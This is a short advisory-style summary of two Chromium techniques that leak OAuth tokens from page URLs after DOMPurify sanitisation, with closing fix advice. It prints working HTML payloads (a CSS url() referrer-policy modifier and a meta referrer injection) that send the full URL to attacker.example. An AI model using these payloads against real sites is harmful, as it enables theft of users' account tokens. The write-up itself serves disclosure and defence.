---
title: "OAuth Token Theft After DOMPurify: Two Chromium Techniques"
date: 2026-12-29
source: "https://blog.voorivex.team/oauth-token-theft-after-dompurify-two-chromium-techniques"
vuln: xss
tags: [xss, dompurify, html-injection, referrer, url-leak, oauth, chromium]
---

# OAuth token theft after DOMPurify without JavaScript

Precondition: `DOMPurify.sanitize(raw)` -> `innerHTML` on a page whose URL contains a token/code; default `strict-origin-when-cross-origin` sends only the origin cross-origin.
Technique 1, CSS `url()` request modifier (Chrome 150+):
```html
<div style="background-image:url('https://attacker.example/x' referrer-policy(unsafe-url))"></div>
<style>*{background-image:url('https://attacker.example/x' referrer-policy(unsafe-url))}</style>
```
DOMPurify allows `style` and has no CSS parser; the modifier overrides the page policy for that image fetch and sends the full URL in `Referer` (path/query, not fragment).
Technique 2, `<meta name="referrer">` parse side effect:
```html
<meta name="referrer" content="unsafe-url"><img src="https://attacker.example/log">
```
DOMPurify removes the `<meta>`, but `DOMParser.parseFromString` parses the entire input first in the live page's execution context; the meta applies `unsafe-url` to the real page before sanitization removes it, then the kept `<img>` loads under the new policy.
This is not a DOMPurify bug: sanitization cleans output but parsing side effects already happened. Test both on any sanitized HTML sink whose URL contains secrets; fix with `Referrer-Policy: no-referrer`, disallow `style`/`referrerpolicy` as needed, and keep tokens out of URLs.